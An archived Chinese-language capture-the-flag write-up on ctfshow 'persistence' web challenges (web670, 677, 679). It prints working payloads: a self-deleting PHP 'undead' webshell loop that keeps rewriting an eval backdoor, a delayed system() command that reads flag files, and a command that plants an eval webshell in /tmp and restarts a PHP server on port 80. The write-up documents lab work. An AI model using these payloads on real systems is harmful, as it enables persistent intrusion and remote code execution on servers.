---
title: ctfshow权限维持
author: 伊卡洛维奇
blog_name: Ikalovic@Hexo
blog_url: https://lunereal.1kal0vic.top/
source_url: https://lunereal.1kal0vic.top/2025/10/30/ctfshow%E6%9D%83%E9%99%90%E7%BB%B4%E6%8C%81
published_at: '2025-10-30'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- -web
summary: 'web670思路一:rm rf 不会删除.开头的文件。写不了.开头的文件，故放弃。 思路二:内存马（不死马）这个应该是预期解，参考链接 分享一个Php免杀和一个隐蔽内存马 - FreeBuf网络安全行业门户 payload:
  123GET:?action=cmdPOST:cmd=file_put_contents(''c...'
license: 版权归原作者所有
content_hash: sha256:0f90382d2fdb745177cf84a8b1614b93388ec7fd9476230d41d02694c2ce27d5
---

> **原文标题**：ctfshow权限维持
> **作者 / 博客**：伊卡洛维奇（[Ikalovic@Hexo](https://lunereal.1kal0vic.top/)）
> **原文链接**：<https://lunereal.1kal0vic.top/2025/10/30/ctfshow%E6%9D%83%E9%99%90%E7%BB%B4%E6%8C%81>
> **发布日期**：2025-10-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## web670

#### 思路一:rm rf 不会删除.开头的文件。

写不了.开头的文件，故放弃。

### 思路二:内存马（不死马）

这个应该是预期解，参考链接 [分享一个Php免杀和一个隐蔽内存马 - FreeBuf网络安全行业门户](https://www.freebuf.com/sectool/332015.html)

payload:

```
GET:?action=cmd

POST:cmd=file_put_contents('chino.php', '<?php ignore_user_abort(true);set_time_limit(0);unlink(__FILE__);$file = \'shell.php\';$code = \'<?php @eval($_POST[1]);?>\';while (1) {file_put_contents($file, $code);usleep(5000);}?>');
```

然后访问shell.php即可rce。

### 思路三:反弹shell

跟内存马有点相似。

## web677

跟之前的题目有了些许变化，在这个目录没有可写入权限，而eval只能执行一句话，所以我们之前的内存马payload用不上了。

但思路跟之前一样：删了文件但是不会删除进程。

所以

```
GET:?action=cmd

POST:cmd=system('sleep 10;cat /f*');
```

这个页面提交这个，打开另一个页面提交action=check。

然后等待就可以获得flag。

## web679

这题难点在于会关闭web服务然后再生成flag。服务都关了，我们自然无法连接服务器，更无法获得flag。

所以我们需要再次启动web服务。由于是www-data权限，⽆法直接启动nginx和php-fpm，但是可以启动php内置服务器`php -S 0.0.0.0:80`，运行命令的根目录就被当成web服务根目录。

payload:

```
cmd=system('cd /tmp;echo "<?php eval(\$_POST[1]);?>" > index.php;sleep 10;php -S 0.0.0.0:80');
```

一样的思路，check不会杀死进程，我们写入一个进程，功能是延迟10s后开启web服务。

然后等待就好，10s后，原本的网址会被映射到/tmp，然后rce即可（注意，连接的网址不变）
